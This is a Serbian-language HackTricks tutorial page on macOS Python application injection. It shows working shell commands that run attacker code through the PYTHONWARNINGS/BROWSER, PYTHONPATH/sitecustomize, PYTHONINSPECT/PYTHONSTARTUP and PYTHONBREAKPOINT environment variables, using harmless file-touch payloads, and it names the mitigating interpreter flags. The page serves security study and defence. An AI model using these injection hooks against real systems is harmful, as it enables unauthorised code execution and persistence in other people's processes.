# <span class="translation-source-anchor" id="macos-python-application-injection"></span>Убризгавање у macOS Python апликације

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="via-the-pythonwarnings-and-browser-environment-variables"></span>Преко променљивих окружења `PYTHONWARNINGS` и `BROWSER`

Ако нападач може да контролише окружење Python процеса, комбинација `PYTHONWARNINGS` и `BROWSER` може да покрене извршавање команди када Python увезе модул `antigravity` током обраде посебно припремљене опције упозорења. Ова техника се ослања на то да `antigravity` отвори URL помоћу Python модула `webbrowser`, који поштује променљиву окружења `BROWSER`.<sup>[[1]](#references)</sup>

```bash
# Generate an example Python script.
echo "print('hi')" > /tmp/script.py

# Create /tmp/hacktricks through the inherited environment.
PYTHONWARNINGS="all:0:antigravity.x:0:0" BROWSER="/bin/sh -c 'touch /tmp/hacktricks' #%s" python3 /tmp/script.py

# With isolated mode, inject the warning rule using -W instead.
BROWSER="/bin/sh -c 'touch /tmp/hacktricks' #%s" python3 -I -W all:0:antigravity.x:0:0 /tmp/script.py
```

## <span class="translation-source-anchor" id="via-pythonpath-and-sitecustomizepy"></span>Преко `PYTHONPATH` и `sitecustomize.py`

Током уобичајеног покретања, Python модул `site` додаје путање специфичне за локацију, а затим покушава да увезе модул под називом `sitecustomize`. Ако нападач постави директоријум коме може да приступи на почетак путање `PYTHONPATH`, нападач који контролише окружење процеса може да наведе Python да увезе злонамерни код пре циљне скрипте. Опција `-S` онемогућава аутоматску иницијализацију модула `site`, док изоловани режим (`-I`) занемарује `PYTHONPATH` и подразумева `-s` и `-E`.<sup>[[2]](#references)[[3]](#references)</sup>

```bash
mkdir -p /tmp/python-startup
cat >/tmp/python-startup/sitecustomize.py <<'EOF'
from pathlib import Path
Path('/tmp/python-sitecustomize-executed').touch()
EOF

PYTHONPATH=/tmp/python-startup python3 /tmp/script.py
```

За постојаност преко уписиве корисничке локације, уместо наслеђеног `PYTHONPATH`, погледајте [Python датотеке за покретање `.pth`, `.start` и `usercustomize`](../../macos-auto-start-locations.md#python-startup-files-pth--usercustomize--sitecustomize).

## <span class="translation-source-anchor" id="via-pythoninspect-and-pythonstartup-after-a-script"></span>Преко `PYTHONINSPECT` и `PYTHONSTARTUP` након покретања скрипте

На CPython-у 3.13 и новијим верзијама, скрипта покренута са `PYTHONINSPECT=1` улази у интерактивну сесију када се заврши. Ако је стандардни улаз терминал и PyREPL је доступан, та сесија извршава датотеку наведену у `PYTHONSTARTUP` **након** циљне скрипте, а пре приказа упита. Стога нападач који контролише обе наслеђене променљиве и читљиву датотеку за покретање може да изврши код у циљном процесу без измене његове скрипте. Ово је окидач након извршавања скрипте, а не уобичајена кука при покретању.<sup>[[3]](#references)[[5]](#references)[[6]](#references)</sup>

```bash
cat >/tmp/python-post.py <<'EOF'
from pathlib import Path
Path('/tmp/python-post-executed').touch()
EOF

# Run from a terminal using CPython 3.13+; exit the resulting prompt with Ctrl-D.
PYTHONINSPECT=1 PYTHONSTARTUP=/tmp/python-post.py python3.13 /tmp/script.py
```

Овај ланац не извршава датотеку за покретање у старијим верзијама CPython-а, када стандардни улаз није терминал или када `PYTHON_BASIC_REPL` приморава употребу основног REPL-а. `-E` и `-I` занемарују променљиве `PYTHON*`. Пре него што се ослоните на овај начин, проверите стварни интерпретатор и контекст терминала.<sup>[[3]](#references)[[5]](#references)</sup>

## <span class="translation-source-anchor" id="via-pythonbreakpoint"></span>Преко `PYTHONBREAKPOINT`

Од Python-а 3.7 (PEP 553), уграђена функција `breakpoint()` увози и позива оно на шта упућује `sys.breakpointhook`, а та мета се преузима из променљиве окружења **`PYTHONBREAKPOINT`** (`package.module.callable`). Увоз именованог модула и позивање функције извршавају се пре него што би се дебагер уобичајено појавио, па нападач који контролише окружење процеса који стигне до позива `breakpoint()` (честог у скриптама за одржавање и отклањање грешака, а понекад и остављеног у путањама продукционог кода) добија могућност извршавања кода.<sup>[[4]](#references)</sup>

```bash
cat >/tmp/bp.py <<'EOF'
import sys
print("before")
breakpoint(*sys.argv[1:])
EOF

# breakpoint() invokes the chosen callable with its arguments
PYTHONBREAKPOINT="os.system" python3 /tmp/bp.py "touch /tmp/py-bp-executed"
ls -la /tmp/py-bp-executed
```

За разлику од `PYTHONWARNINGS`/`PYTHONPATH`, овај приступ захтева да циљ заиста дође до позива `breakpoint()`, али функционише и искључиво путем **споредних ефеката увоза** именованог модула (усмерите га на било који модул који се може увести — на пример, на модул постављен на почетак путање `PYTHONPATH` — чији код се извршава на највишем нивоу). Постављање вредности `PYTHONBREAKPOINT=0` потпуно онемогућава куку.



## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [Хаковање помоћу променљивих окружења - elttam](https://www.elttam.com/blog/env/)
- [2] [site — кука за конфигурацију специфичну за сајт](https://docs.python.org/3/library/site.html)
- [3] [Командна линија и окружење језика Python](https://docs.python.org/3/using/cmdline.html)
- [4] [PEP 553 — уграђена функција breakpoint() и променљива PYTHONBREAKPOINT](https://peps.python.org/pep-0553/)
- [5] [CPython REPL рутирање интерпретатора (`Modules/main.c`)](https://github.com/python/cpython/blob/v3.15.2/Modules/main.c)
- [6] [CPython PyREPL извршавање датотеке при покретању (`Lib/_pyrepl/main.py`)](https://github.com/python/cpython/blob/v3.15.2/Lib/_pyrepl/main.py)
{{#include ../../../banners/hacktricks-training.md}}
